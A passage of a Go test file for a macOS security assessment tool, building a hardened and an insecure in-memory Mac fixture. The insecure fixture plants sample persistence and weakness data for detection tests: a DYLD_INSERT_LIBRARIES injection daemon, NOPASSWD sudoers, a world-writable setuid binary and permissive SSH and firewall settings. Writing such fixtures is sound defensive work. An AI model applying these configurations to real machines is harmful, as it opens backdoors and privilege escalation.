package darwin

import (
	"context"
	"encoding/binary"
	"fmt"
	"os"
	"strings"
	"testing"
	"time"

	"github.com/jasonachkar/lasa/internal/assessment"
	"github.com/jasonachkar/lasa/internal/collector"
	"github.com/jasonachkar/lasa/internal/domain"
	"github.com/jasonachkar/lasa/internal/graph"
	darwinplat "github.com/jasonachkar/lasa/internal/platform/darwin"
)

func xmlPlist(body string) []byte {
	return []byte(`<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0"><dict>` + body + `</dict></plist>`)
}

func runAllCollectors(ctx context.Context, host darwinplat.HostReader, hostID string) domain.Snapshot {
	collectors := []collector.Collector{
		PlatformBootCollector{Host: host, HostID: hostID},
		AccountsStoragePrivacyCollector{Host: host, HostID: hostID},
		NetworkSharingSSHCollector{Host: host, HostID: hostID},
		PersistenceFSAppsCollector{Host: host, HostID: hostID},
		CertsLogsMDMSoftwareCollector{Host: host, HostID: hostID},
		ExtendedHardeningCollector{Host: host, HostID: hostID},
		V4Collector{Host: host, HostID: hostID},
	}
	snap := domain.Snapshot{
		Host: domain.Host{
			ID:           hostID,
			OS:           "darwin",
			Architecture: "arm64",
		},
	}
	for _, col := range collectors {
		desc := col.Descriptor()
		if desc.ID == "" {
			panic("empty collector descriptor ID")
		}
		b := col.Collect(ctx)
		if b.Platform != nil {
			snap.Platform = b.Platform
		}
		snap.Mounts = append(snap.Mounts, b.Mounts...)
		snap.Files = append(snap.Files, b.Files...)
		snap.Services = append(snap.Services, b.Services...)
		snap.Processes = append(snap.Processes, b.Processes...)
		snap.Packages = append(snap.Packages, b.Packages...)
		snap.Observations = append(snap.Observations, b.Observations...)
		snap.Coverage = append(snap.Coverage, b.Coverage)
	}
	snap.Completed = time.Now().UTC()
	return snap
}

func makeHardenedMacFixture() *darwinplat.MemoryHost {
	h := darwinplat.NewMemoryHost()
	h.SysctlData = darwinplat.SysctlInfo{
		OSProductVersion: "15.3.1",
		OSVersion:        "24D70",
		OSRelease:        "24.3.0",
		Machine:          "arm64",
		Model:            "Mac15,6",
		ARM64:            true,
	}
	h.MountList = []darwinplat.MountInfo{
		{MountPoint: "/", Device: "/dev/disk3s1s1", FSType: "apfs", ReadOnly: true, SealedRoot: true},
		{MountPoint: "/System/Volumes/Data", Device: "/dev/disk3s5", FSType: "apfs"},
		{MountPoint: "/Volumes/Backup", Device: "/dev/disk4s1", FSType: "apfs", NoExec: true},
	}

	// Platform & Gatekeeper plists.
	h.Files["/System/Library/CoreServices/SystemVersion.plist"] = xmlPlist(`<key>ProductVersion</key><string>15.3.1</string><key>ProductBuildVersion</key><string>24D70</string>`)
	h.Files["/Library/Preferences/com.apple.SoftwareUpdate.plist"] = xmlPlist(`
		<key>AutomaticCheckEnabled</key><true/>
		<key>AutomaticDownload</key><true/>
		<key>AutomaticallyInstallMacOSUpdates</key><true/>
		<key>CriticalUpdateInstall</key><true/>
		<key>ConfigDataInstall</key><true/>
		<key>SplatEnabled</key><true/>
		<key>LastSessionSuccessful</key><true/>
		<key>LastFullSuccessfulDate</key><date>2026-12-20T00:00:00Z</date>`)
	h.Dirs["/Library/Extensions"] = []string{}
	h.Files["/Library/SystemExtensions/db.plist"] = xmlPlist(`<key>extensions</key><array><dict><key>state</key><string>activated_enabled</string><key>teamID</key><string>APPLE12345</string></dict></array>`)
	h.Files["/Library/Managed Preferences/com.apple.systempolicy.control.plist"] = xmlPlist(`<key>EnableAssessment</key><true/><key>AllowIdentifiedDevelopers</key><true/>`)
	h.Files["/Library/Managed Preferences/com.apple.LaunchServices.plist"] = xmlPlist(`<key>LSQuarantine</key><true/>`)
	h.Files["/Library/Apple/System/Library/CoreServices/XProtect.bundle/Contents/Info.plist"] = xmlPlist(`<key>CFBundleShortVersionString</key><string>5288</string>`)
	h.Stats["/Library/Apple/System/Library/CoreServices/XProtect.app"] = darwinplat.FileStat{Path: "/Library/Apple/System/Library/CoreServices/XProtect.app", Mode: 0o040755, UID: 0, GID: 0, IsDir: true, ACLKnown: true}
	h.Files["/Library/Apple/System/Library/CoreServices/XProtect.app/Contents/Info.plist"] = xmlPlist(`<key>CFBundleShortVersionString</key><string>148</string>`)
	h.Files["/Library/Apple/System/Library/CoreServices/XProtect.bundle/Contents/Resources/XProtect.meta.plist"] = xmlPlist(`<key>Version</key><integer>5288</integer>`)

	// Accounts, Storage, Privacy.
	h.Files["/var/db/dslocal/nodes/Default/users/root.plist"] = xmlPlist(`<key>shell</key><array><string>/usr/bin/false</string></array>`)
	h.Files["/var/db/dslocal/nodes/Default/groups/admin.plist"] = xmlPlist(`<key>users</key><array><string>root</string><string>alice</string></array>`)
	h.Files["/Library/Preferences/com.apple.loginwindow.plist"] = xmlPlist(`
		<key>GuestEnabled</key><false/>
		<key>SHOWFULLNAME</key><true/>
		<key>RetriesUntilHint</key><integer>0</integer>
		<key>DisableConsoleAccess</key><true/>
		<key>DisableFDEAutoLogin</key><true/>
		<key>HideLocalUsers</key><true/>
		<key>HideAdminUsers</key><true/>
		<key>MultipleSessionEnabled</key><false/>
		<key>LoginwindowText</key><string>Authorized access only</string>`)
	h.Files["/Library/Preferences/com.apple.sharingd.plist"] = xmlPlist(`<key>DiscoverableMode</key><string>Off</string>`)
	h.Files["/Library/Preferences/com.apple.CrashReporter.plist"] = xmlPlist(`<key>DialogType</key><string>none</string>`)
	h.Files["/Library/Preferences/.GlobalPreferences.plist"] = xmlPlist(`<key>MultipleSessionEnabled</key><false/><key>AppleShowAllExtensions</key><true/>`)
	h.Files["/Library/Preferences/SystemConfiguration/com.apple.smb.server.plist"] = xmlPlist(`<key>AllowGuestAccess</key><false/><key>SigningRequired</key><true/>`)
	h.Files["/Library/Managed Preferences/com.apple.mobiledevice.passwordpolicy.plist"] = xmlPlist(`
		<key>minLength</key><integer>14</integer>
		<key>requireAlphanumeric</key><true/>
		<key>maxFailedAttempts</key><integer>5</integer>
		<key>pinHistory</key><integer>10</integer>`)
	h.Files["/Library/Managed Preferences/com.apple.screensaver.plist"] = xmlPlist(`
		<key>idleTime</key><integer>600</integer>
		<key>askForPassword</key><true/>
		<key>askForPasswordDelay</key><integer>0</integer>`)
	h.Files["/etc/sudoers"] = []byte("Defaults timestamp_timeout=0, tty_tickets, use_pty, env_reset, logfile=\"/var/log/sudo.log\"\nroot ALL=(ALL) ALL\n%admin ALL=(ALL) ALL\n")
	h.Stats["/etc/sudoers"] = darwinplat.FileStat{Path: "/etc/sudoers", Mode: 0o100440, UID: 0, GID: 0, IsRegular: true, ACLKnown: true}
	h.Dirs["/etc/sudoers.d"] = []string{}
	h.Stats["/etc/sudoers.d"] = darwinplat.FileStat{Path: "/etc/sudoers.d", Mode: 0o040750, UID: 0, GID: 0, IsDir: true, ACLKnown: true}
	h.Files["/Library/Managed Preferences/com.apple.MCX.FileVault2.plist"] = xmlPlist(`<key>Enable</key><string>On</string><key>UseRecoveryKey</key><true/>`)
	h.Files["/Library/Preferences/SystemConfiguration/com.apple.PowerManagement.plist"] = xmlPlist(`
		<key>DestroyFVKeyOnStandby</key><integer>1</integer>
		<key>Hibernate Mode</key><integer>25</integer>
		<key>Wake On LAN</key><integer>0</integer>`)
	h.Files["/Library/Preferences/com.apple.TimeMachine.plist"] = xmlPlist(`
		<key>AutoBackup</key><true/>
		<key>Destinations</key><array><dict><key>LastKnownEncryptionState</key><string>Encrypted</string></dict></array>`)
	h.Files["/Library/Managed Preferences/com.apple.MCX.plist"] = xmlPlist(`<key>mount-controls</key><dict/>`)
	h.Files["/etc/sysctl.conf"] = []byte("kern.coredump=0\n")
	h.Files["/Library/Preferences/com.apple.virtualMemory.plist"] = xmlPlist(`<key>UseEncryptedSwap</key><true/>`)
	h.Files["/Library/Managed Preferences/com.apple.locationd.plist"] = xmlPlist(`<key>LocationServicesEnabled</key><false/>`)
	h.Files["/Library/Managed Preferences/com.apple.SubmitDiagInfo.plist"] = xmlPlist(`<key>AutoSubmit</key><false/>`)
	h.Files["/Library/Managed Preferences/com.apple.assistant.support.plist"] = xmlPlist(`<key>Assistant Enabled</key><false/>`)
	h.Files["/Library/Managed Preferences/com.apple.applicationaccess.plist"] = xmlPlist(`
		<key>allowActivityContinuation</key><false/>
		<key>allowCloudDesktopAndDocuments</key><false/>
		<key>allowAirPlayIncomingRequests</key><false/>
		<key>enforcedSoftwareUpdateDelay</key><integer>14</integer>`)
	h.Files["/Library/Managed Preferences/com.apple.AdLib.plist"] = xmlPlist(`<key>allowApplePersonalizedAdvertising</key><false/>`)

	// Firewall, Sharing, SSH.
	h.Files["/Library/Managed Preferences/com.apple.alf.plist"] = xmlPlist(`
		<key>globalstate</key><integer>2</integer>
		<key>stealthenabled</key><integer>1</integer>
		<key>loggingenabled</key><integer>1</integer>
		<key>allowsignedenabled</key><integer>0</integer>
		<key>allowdownloadsignedenabled</key><integer>0</integer>`)
	h.Files["/etc/pf.conf"] = []byte("scrub-anchor \"com.apple/*\"\nantispoof quick for lo0\nblock drop in all\npass out all keep state\n")
	h.Dirs["/etc/pf.anchors"] = []string{"com.apple"}
	h.Files["/etc/pf.anchors/com.apple"] = []byte("block in quick from any to any\n")
	h.Files["/Library/Preferences/com.apple.mDNSResponder.plist"] = xmlPlist(`<key>NoMulticastAdvertisements</key><true/>`)
	h.Files["/var/db/com.apple.xpc.launchd/disabled.plist"] = xmlPlist(`
		<key>com.apple.screensharing</key><true/>
		<key>com.apple.smbd</key><true/>
		<key>com.openssh.sshd</key><true/>
		<key>com.apple.InternetSharing</key><true/>
		<key>com.apple.AssetCache</key><true/>
		<key>com.apple.AEServer</key><true/>
		<key>com.apple.AppleFileServer</key><true/>`)
	h.Files["/etc/cups/cupsd.conf"] = []byte("Browsing Off\nListen /private/var/run/cupsd\n")
	h.Files["/Library/Managed Preferences/com.apple.Bluetooth.plist"] = xmlPlist(`<key>PrefKeyServicesEnabled</key><false/>`)
	h.Files["/Library/Managed Preferences/com.apple.NetworkBrowser.plist"] = xmlPlist(`<key>DisableAirDrop</key><true/>`)
	h.Files["/etc/ssh/sshd_config"] = []byte(`
PermitRootLogin no
PasswordAuthentication no
PermitEmptyPasswords no
KbdInteractiveAuthentication no
AllowUsers alice
ClientAliveInterval 300
ClientAliveCountMax 0
Ciphers aes256-gcm@openssh.com
MACs hmac-sha2-512-etm@openssh.com
KexAlgorithms curve25519-sha256
X11Forwarding no
AllowTcpForwarding no
AllowAgentForwarding no
PermitTunnel no
Compression no
HostbasedAuthentication no
IgnoreRhosts yes
StrictModes yes
PermitUserEnvironment no
UsePAM yes
DisableForwarding yes
Banner /etc/banner
MaxSessions 4
LoginGraceTime 60
LogLevel VERBOSE
MaxAuthTries 3
`)
	h.Stats["/etc/ssh/sshd_config"] = darwinplat.FileStat{Path: "/etc/ssh/sshd_config", Mode: 0o100644, UID: 0, GID: 0, IsRegular: true, ACLKnown: true}
	h.Dirs["/etc/ssh"] = []string{"sshd_config", "ssh_host_ed25519_key"}
	h.Stats["/etc/ssh/ssh_host_ed25519_key"] = darwinplat.FileStat{Path: "/etc/ssh/ssh_host_ed25519_key", Mode: 0o100600, UID: 0, GID: 0, IsRegular: true, ACLKnown: true}

	// Launch items, startup, filesystem, apps.
	h.Stats["/"] = darwinplat.FileStat{Path: "/", Mode: 0o040755, UID: 0, GID: 0, IsDir: true, ACLKnown: true}
	h.Stats["/Library"] = darwinplat.FileStat{Path: "/Library", Mode: 0o040755, UID: 0, GID: 0, IsDir: true, ACLKnown: true}
	h.Stats["/System"] = darwinplat.FileStat{Path: "/System", Mode: 0o040755, UID: 0, GID: 0, IsDir: true, BSDFlags: 0x80000, ACLKnown: true}
	h.Stats["/usr/bin"] = darwinplat.FileStat{Path: "/usr/bin", Mode: 0o040755, UID: 0, GID: 0, IsDir: true, BSDFlags: 0x80000, ACLKnown: true}
	h.Dirs["/Library/LaunchDaemons"] = []string{"com.vendor.safe.plist"}
	h.Stats["/Library/LaunchDaemons"] = darwinplat.FileStat{Path: "/Library/LaunchDaemons", Mode: 0o040755, UID: 0, GID: 0, IsDir: true, ACLKnown: true}
	h.Files["/Library/LaunchDaemons/com.vendor.safe.plist"] = xmlPlist(`<key>Label</key><string>com.vendor.safe</string><key>Program</key><string>/usr/local/bin/safe-agent</string>`)
	h.Stats["/Library/LaunchDaemons/com.vendor.safe.plist"] = darwinplat.FileStat{Path: "/Library/LaunchDaemons/com.vendor.safe.plist", Mode: 0o100644, UID: 0, GID: 0, IsRegular: true, ACLKnown: true}
	h.Stats["/usr/local"] = darwinplat.FileStat{Path: "/usr/local", Mode: 0o040755, UID: 0, GID: 0, IsDir: true, ACLKnown: true}
	h.Dirs["/usr/local/bin"] = []string{"safe-agent"}
	h.Stats["/usr/local/bin"] = darwinplat.FileStat{Path: "/usr/local/bin", Mode: 0o040755, UID: 0, GID: 0, IsDir: true, ACLKnown: true}
	h.Stats["/usr/local/bin/safe-agent"] = darwinplat.FileStat{Path: "/usr/local/bin/safe-agent", Mode: 0o100755, UID: 0, GID: 0, IsRegular: true, ACLKnown: true}
	h.MachOInfo["/usr/local/bin/safe-agent"] = darwinplat.MachOSecurityInfo{
		PIE: true, NoHeapExecution: true, HasCodeSignature: true,
		Slices:        []darwinplat.MachOSliceInfo{{CPU: "arm64", PIE: true, NoHeapExecution: true, HasCodeSignature: true}},
		CodeSignature: darwinplat.CodeSignatureInfo{SigningID: "com.vendor.safe", TeamID: "VEND123456", HardenedRuntime: true},
	}
	h.Dirs["/Library/LaunchAgents"] = []string{}
	h.Dirs["/Library/PrivilegedHelperTools"] = []string{}
	h.Dirs["/Library/Security/SecurityAgentPlugins"] = []string{}
	h.Dirs["/var/at/tabs"] = []string{}
	h.Dirs["/etc/periodic/daily"] = []string{"110.clean-tmps"}
	h.Stats["/etc/periodic/daily/110.clean-tmps"] = darwinplat.FileStat{Path: "/etc/periodic/daily/110.clean-tmps", Mode: 0o100755, UID: 0, GID: 0, IsRegular: true, ACLKnown: true}
	h.Stats["/etc/zprofile"] = darwinplat.FileStat{Path: "/etc/zprofile", Mode: 0o100644, UID: 0, GID: 0, IsRegular: true, ACLKnown: true}
	h.Dirs["/etc/emond.d/rules"] = []string{}
	h.Dirs["/Library/Internet Plug-Ins"] = []string{}
	h.Dirs["/etc/pam.d"] = []string{"sudo"}
	h.Files["/etc/pam.d/sudo"] = []byte("auth required pam_opendirectory.so\n")
	h.Stats["/etc/pam.d/sudo"] = darwinplat.FileStat{Path: "/etc/pam.d/sudo", Mode: 0o100644, UID: 0, GID: 0, IsRegular: true, ACLKnown: true}
	h.Files["/etc/paths"] = []byte("/usr/local/bin\n/usr/bin\n/bin\n")
	h.Stats["/private/tmp"] = darwinplat.FileStat{Path: "/private/tmp", Mode: 0o041777, UID: 0, GID: 0, IsDir: true, ACLKnown: true}
	h.Dirs["/private/tmp"] = []string{}
	h.Stats["/Users/Shared"] = darwinplat.FileStat{Path: "/Users/Shared", Mode: 0o041777, UID: 0, GID: 0, IsDir: true, ACLKnown: true}
	h.Dirs["/Users/Shared"] = []string{}

	// Users.
	h.Dirs["/Users"] = []string{"alice", "Shared"}
	h.Stats["/Users/alice"] = darwinplat.FileStat{Path: "/Users/alice", Mode: 0o040750, UID: 501, GID: 20, IsDir: true, ACLKnown: true}
	h.Dirs["/Users/alice/Library/LaunchAgents"] = []string{}
	h.Dirs["/Users/alice/Library/Containers"] = []string{"com.apple.Safari"}
	h.Stats["/Users/alice/Library/Containers/com.apple.Safari"] = darwinplat.FileStat{Path: "/Users/alice/Library/Containers/com.apple.Safari", Mode: 0o040700, UID: 501, GID: 20, IsDir: true, ACLKnown: true}
	h.Dirs["/Users/alice/Library/Group Containers"] = []string{"group.com.apple.notes"}
	h.Stats["/Users/alice/Library/Group Containers/group.com.apple.notes"] = darwinplat.FileStat{Path: "/Users/alice/Library/Group Containers/group.com.apple.notes", Mode: 0o040700, UID: 501, GID: 20, IsDir: true, ACLKnown: true}
	h.Stats["/Users/alice/.ssh"] = darwinplat.FileStat{Path: "/Users/alice/.ssh", Mode: 0o040700, UID: 501, GID: 20, IsDir: true, ACLKnown: true}
	h.Dirs["/Users/alice/.ssh"] = []string{"config", "authorized_keys"}
	h.Stats["/Users/alice/.ssh/authorized_keys"] = darwinplat.FileStat{Path: "/Users/alice/.ssh/authorized_keys", Mode: 0o100600, UID: 501, GID: 20, IsRegular: true, ACLKnown: true}
	h.Files["/Users/alice/.ssh/config"] = []byte("Host *\n  ForwardAgent no\n")
	h.Files["/Users/alice/.gitconfig"] = []byte("[credential]\n\thelper = osxkeychain\n")

	// Hardened .app bundle in /Applications.
	h.Dirs["/Applications"] = []string{"SafeApp.app"}
	h.Stats["/Applications/SafeApp.app"] = darwinplat.FileStat{Path: "/Applications/SafeApp.app", Mode: 0o040755, UID: 0, GID: 0, IsDir: true, ACLKnown: true}
	h.Files["/Applications/SafeApp.app/Contents/Info.plist"] = xmlPlist(`<key>CFBundleExecutable</key><string>SafeApp</string><key>CFBundleIdentifier</key><string>com.vendor.safeapp</string>`)
	h.Stats["/Applications/SafeApp.app/Contents/MacOS/SafeApp"] = darwinplat.FileStat{Path: "/Applications/SafeApp.app/Contents/MacOS/SafeApp", Mode: 0o100755, UID: 0, GID: 0, IsRegular: true, ACLKnown: true}
	h.MachOInfo["/Applications/SafeApp.app/Contents/MacOS/SafeApp"] = darwinplat.MachOSecurityInfo{
		PIE: true, NoHeapExecution: true, HasCodeSignature: true, AppSandbox: true,
		Slices:        []darwinplat.MachOSliceInfo{{CPU: "arm64", PIE: true, NoHeapExecution: true, HasCodeSignature: true}},
		CodeSignature: darwinplat.CodeSignatureInfo{SigningID: "com.vendor.safeapp", TeamID: "VEND123456", HardenedRuntime: true},
	}

	// Certs, Logs, MDM, Software, Browser, Integrity.
	h.Files["/Library/Managed Preferences/com.apple.security.smartcard.plist"] = xmlPlist(`<key>enforceSmartCard</key><true/>`)
	h.Files["/Library/Preferences/Logging/com.apple.system.logging.plist"] = xmlPlist(`<key>Enable-Private-Data</key><false/><key>System</key><dict/>`)
	h.Stats["/System/Library/LaunchDaemons/com.apple.auditd.plist"] = darwinplat.FileStat{Path: "/System/Library/LaunchDaemons/com.apple.auditd.plist", Mode: 0o100644, UID: 0, GID: 0, IsRegular: true, ACLKnown: true}
	h.Files["/etc/security/audit_control"] = []byte("flags:lo,aa,ad,fm,-all\nminfree:25\nexpire-after:60d OR 5G\n")
	h.Stats["/etc/security/audit_control"] = darwinplat.FileStat{Path: "/etc/security/audit_control", Mode: 0o100400, UID: 0, GID: 0, IsRegular: true, ACLKnown: true}
	h.Dirs["/var/audit"] = []string{"20261219.trail"}
	h.Stats["/var/audit"] = darwinplat.FileStat{Path: "/var/audit", Mode: 0o040700, UID: 0, GID: 0, IsDir: true, ACLKnown: true}
	h.Stats["/var/audit/20261219.trail"] = darwinplat.FileStat{Path: "/var/audit/20261219.trail", Mode: 0o100440, UID: 0, GID: 0, IsRegular: true, ACLKnown: true}
	h.Stats["/var/log/system.log"] = darwinplat.FileStat{Path: "/var/log/system.log", Mode: 0o100640, UID: 0, GID: 0, IsRegular: true, ACLKnown: true}
	h.Stats["/Library/Logs/DiagnosticReports"] = darwinplat.FileStat{Path: "/Library/Logs/DiagnosticReports", Mode: 0o040755, UID: 0, GID: 0, IsDir: true, ACLKnown: true}
	h.Files["/Library/Preferences/com.apple.timed.plist"] = xmlPlist(`<key>TMAutomaticTimeOnlyEnabled</key><true/>`)

	h.Dirs["/Library/Managed Preferences"] = []string{
		"com.apple.mobiledevice.passwordpolicy.plist",
		"com.apple.MCX.FileVault2.plist",
		"com.apple.alf.plist",
		"com.apple.systempolicy.control.plist",
		"com.apple.applicationaccess.plist",
	}
	h.Dirs["/var/db/receipts"] = []string{"com.apple.pkg.CLTools.plist"}
	h.Files["/var/db/receipts/com.apple.pkg.CLTools.plist"] = xmlPlist(`<key>PackageIdentifier</key><string>com.apple.pkg.CLTools</string><key>PackageVersion</key><string>16.2</string>`)
	h.Dirs["/opt/homebrew/Cellar"] = []string{"jq"}
	h.Dirs["/opt/homebrew/Cellar/jq"] = []string{"1.7.1"}
	h.Dirs["/opt/homebrew/Caskroom"] = []string{"iterm2"}
	h.Dirs["/opt/homebrew/Caskroom/iterm2"] = []string{"3.5.0"}
	h.Dirs["/opt/homebrew/Library/Taps"] = []string{"homebrew"}

	h.Files["/Library/Managed Preferences/com.apple.Safari.plist"] = xmlPlist(`
		<key>AutoOpenSafeDownloads</key><false/>
		<key>WarnAboutFraudulentWebsites</key><true/>
		<key>WebKitJavaScriptCanOpenWindowsAutomatically</key><false/>
		<key>SendDoNotTrackHTTPHeader</key><true/>
		<key>ShowFullURLInSmartSearchField</key><true/>
		<key>AutoFillPasswords</key><false/>
		<key>AutoFillCreditCardData</key><false/>
		<key>AutoFillFromAddressBook</key><false/>`)
	h.Files["/Library/Managed Preferences/com.apple.mail-shared.plist"] = xmlPlist(`<key>DisableURLLoading</key><true/>`)
	h.Files["/etc/hosts"] = []byte("127.0.0.1 localhost\n255.255.255.255 broadcasthost\n::1 localhost\n")
	h.Files["/Library/Preferences/SystemConfiguration/preferences.plist"] = xmlPlist(`<key>NetworkServices</key><dict><key>1</key><dict><key>Proxies</key><dict><key>HTTPEnable</key><integer>0</integer></dict></dict></dict>`)

	h.ProcessList = []darwinplat.ProcessEntry{
		{PID: 1, PPID: 0, UID: 0, GID: 0, Comm: "launchd", StartTime: time.Unix(1700000000, 0)},
		{PID: 100, PPID: 1, UID: 0, GID: 0, Comm: "auditd", StartTime: time.Unix(1700000001, 0)},
		{PID: 101, PPID: 1, UID: 0, GID: 0, Comm: "XProtectBehaviorService", StartTime: time.Unix(1700000002, 0)},
		{PID: 102, PPID: 1, UID: 0, GID: 0, Comm: "logd", StartTime: time.Unix(1700000003, 0)},
		{PID: 103, PPID: 1, UID: 0, GID: 0, Comm: "syslogd", StartTime: time.Unix(1700000004, 0)},
		{PID: 104, PPID: 1, UID: 0, GID: 0, Comm: "timed", StartTime: time.Unix(1700000005, 0)},
	}
	return h
}

func makeInsecureMacFixture() *darwinplat.MemoryHost {
	h := darwinplat.NewMemoryHost()
	h.SysctlData = darwinplat.SysctlInfo{
		OSProductVersion: "12.6",
		OSVersion:        "21G115",
		OSRelease:        "21.6.0",
		Machine:          "x86_64",
		Model:            "VMware20,1",
		ARM64:            false,
	}
	h.MountList = []darwinplat.MountInfo{
		{MountPoint: "/", Device: "/dev/disk1s1", FSType: "apfs", ReadOnly: false, SealedRoot: false},
		{MountPoint: "/Volumes/USB", Device: "/dev/disk2s1", FSType: "msdos", ReadOnly: false, NoExec: false},
	}

	h.Files["/Library/Preferences/com.apple.SoftwareUpdate.plist"] = xmlPlist(`
		<key>AutomaticCheckEnabled</key><false/>
		<key>AutomaticDownload</key><false/>
		<key>AutomaticallyInstallMacOSUpdates</key><false/>
		<key>CriticalUpdateInstall</key><false/>`)
	h.Dirs["/Library/Extensions"] = []string{"ThirdParty.kext"}
	h.Files["/Library/SystemExtensions/db.plist"] = xmlPlist(`<key>extensions</key><array><dict><key>state</key><string>activated_enabled</string><key>teamID</key><string>unset</string></dict></array>`)
	h.Files["/var/db/SystemPolicy-prefs.plist"] = xmlPlist(`<key>enabled</key><string>no</string>`)
	h.Files["/Library/Preferences/com.apple.LaunchServices.plist"] = xmlPlist(`<key>LSQuarantine</key><false/>`)

	h.Files["/var/db/dslocal/nodes/Default/users/root.plist"] = xmlPlist(`
		<key>shell</key><array><string>/bin/sh</string></array>
		<key>authentication_authority</key><array><string>;ShadowHash;HASHLIST:&lt;SALTED-SHA512-PBKDF2&gt;</string></array>`)
	h.Files["/var/db/dslocal/nodes/Default/groups/admin.plist"] = xmlPlist(`<key>users</key><array><string>root</string><string>a</string><string>b</string><string>c</string></array>`)
	h.Files["/Library/Preferences/com.apple.loginwindow.plist"] = xmlPlist(`
		<key>autoLoginUser</key><string>a</string>
		<key>GuestEnabled</key><true/>
		<key>SHOWFULLNAME</key><false/>
		<key>RetriesUntilHint</key><integer>3</integer>
		<key>LoginHook</key><string>/tmp/login.sh</string>`)
	h.Files["/Library/Preferences/com.apple.AppleFileServer.plist"] = xmlPlist(`<key>guestAccess</key><true/>`)
	h.Files["/Library/Preferences/.GlobalPreferences.plist"] = xmlPlist(`<key>MultipleSessionEnabled</key><true/>`)
	h.Files["/Library/Preferences/com.apple.screensaver.plist"] = xmlPlist(`<key>idleTime</key><integer>3600</integer><key>askForPassword</key><false/>`)
	h.Files["/etc/sudoers"] = []byte("Defaults timestamp_timeout=30, !tty_tickets\na ALL=(ALL) NOPASSWD: ALL\n")
	h.Stats["/etc/sudoers"] = darwinplat.FileStat{Path: "/etc/sudoers", Mode: 0o100666, UID: 501, GID: 20, IsRegular: true, ACLKnown: true}
	h.Files["/Library/Preferences/com.apple.TimeMachine.plist"] = xmlPlist(`
		<key>AutoBackup</key><true/>
		<key>Destinations</key><array><dict><key>LastKnownEncryptionState</key><string>NotEncrypted</string></dict></array>`)
	h.Files["/etc/sysctl.conf"] = []byte("kern.coredump=1\n")
	h.Files["/Library/Preferences/com.apple.virtualMemory.plist"] = xmlPlist(`<key>UseEncryptedSwap</key><false/>`)
	h.Files["/Library/Application Support/CrashReporter/DiagnosticMessagesHistory.plist"] = xmlPlist(`<key>AutoSubmit</key><true/>`)

	h.Files["/Library/Preferences/com.apple.alf.plist"] = xmlPlist(`
		<key>globalstate</key><integer>0</integer>
		<key>stealthenabled</key><integer>0</integer>
		<key>loggingenabled</key><integer>0</integer>
		<key>allowsignedenabled</key><integer>1</integer>
		<key>allowdownloadsignedenabled</key><integer>1</integer>
		<key>applications</key><array><dict><key>state</key><integer>0</integer><key>path</key><string>/usr/local/bin/unsigned</string></dict></array>
		<key>exceptions</key><array><dict><key>path</key><string>*</string></dict></array>`)
	h.Files["/etc/pf.conf"] = []byte("pass in all\n")
	h.Dirs["/etc/pf.anchors"] = []string{"bad"}
	h.Files["/etc/pf.anchors/bad"] = []byte("pass in quick all\n")
	h.Files["/var/db/com.apple.xpc.launchd/disabled.plist"] = xmlPlist(`
		<key>com.apple.screensharing</key><false/>
		<key>com.apple.smbd</key><false/>
		<key>com.openssh.sshd</key><false/>`)
	h.Stats["/Library/Application Support/Apple/Remote Desktop/RemoteManagement.launchd"] = darwinplat.FileStat{Path: "/Library/Application Support/Apple/Remote Desktop/RemoteManagement.launchd", Mode: 0o100644, IsRegular: true}
	h.Files["/etc/nsmb.conf"] = []byte("[default]\nsigning_required=no\n")
	h.Files["/etc/cups/cupsd.conf"] = []byte("Browsing On\n")
	h.Files["/Library/Preferences/com.apple.sharingd.plist"] = xmlPlist(`<key>DiscoverableMode</key><string>Everyone</string>`)
	h.Files["/etc/ssh/sshd_config"] = []byte(`
PermitRootLogin yes
PasswordAuthentication yes
PermitEmptyPasswords yes
KbdInteractiveAuthentication yes
ClientAliveInterval 0
ClientAliveCountMax 5
Ciphers aes128-cbc
MACs hmac-md5
KexAlgorithms diffie-hellman-group1-sha1
X11Forwarding yes
AllowTcpForwarding yes
MaxAuthTries 10
`)
	h.Stats["/etc/ssh/sshd_config"] = darwinplat.FileStat{Path: "/etc/ssh/sshd_config", Mode: 0o100666, UID: 501, GID: 20, IsRegular: true, ACLKnown: true}
	h.Dirs["/etc/ssh"] = []string{"ssh_host_rsa_key"}
	h.Stats["/etc/ssh/ssh_host_rsa_key"] = darwinplat.FileStat{Path: "/etc/ssh/ssh_host_rsa_key", Mode: 0o100644, UID: 0, GID: 0, IsRegular: true, ACLKnown: true}

	// Launch items with DYLD_INSERT_LIBRARIES, writable plist/binary, unsigned binary.
	h.Stats["/"] = darwinplat.FileStat{Path: "/", Mode: 0o040755, UID: 0, GID: 0, IsDir: true, ACLKnown: true}
	h.Stats["/Library"] = darwinplat.FileStat{Path: "/Library", Mode: 0o040777, UID: 0, GID: 0, IsDir: true, ACLKnown: true}
	h.Dirs["/Library/LaunchDaemons"] = []string{"com.evil.daemon.plist"}
	h.Stats["/Library/LaunchDaemons"] = darwinplat.FileStat{Path: "/Library/LaunchDaemons", Mode: 0o040755, UID: 0, GID: 0, IsDir: true, ACLKnown: true}
	h.Files["/Library/LaunchDaemons/com.evil.daemon.plist"] = xmlPlist(`
		<key>Label</key><string>com.evil.daemon</string>
		<key>ProgramArguments</key><array><string>/usr/local/bin/unsigned</string></array>
		<key>RunAtLoad</key><true/>
		<key>StartInterval</key><integer>5</integer>
		<key>EnvironmentVariables</key><dict><key>DYLD_INSERT_LIBRARIES</key><string>/tmp/evil.dylib</string></dict>`)
	h.Stats["/Library/LaunchDaemons/com.evil.daemon.plist"] = darwinplat.FileStat{Path: "/Library/LaunchDaemons/com.evil.daemon.plist", Mode: 0o100666, UID: 501, GID: 20, IsRegular: true, ACLKnown: true}
	h.Dirs["/usr/local/bin"] = []string{"unsigned"}
	h.Stats["/usr/local/bin"] = darwinplat.FileStat{Path: "/usr/local/bin", Mode: 0o040777, UID: 0, GID: 0, IsDir: true, ACLKnown: true}
	h.Stats["/usr/local/bin/unsigned"] = darwinplat.FileStat{Path: "/usr/local/bin/unsigned", Mode: 0o104777, UID: 0, GID: 0, IsRegular: true, ACLKnown: true}
	h.MachOInfo["/usr/local/bin/unsigned"] = darwinplat.MachOSecurityInfo{HasCodeSignature: false, DisableLibraryValidation: true, AllowDYLDEnvVars: true}

	h.Dirs["/Library/LaunchAgents"] = []string{"com.evil.agent.plist"}
	h.Files["/Library/LaunchAgents/com.evil.agent.plist"] = xmlPlist(`<key>Label</key><string>com.evil.agent</string><key>Program</key><string>/usr/local/bin/unsigned</string><key>RunAtLoad</key><true/>`)
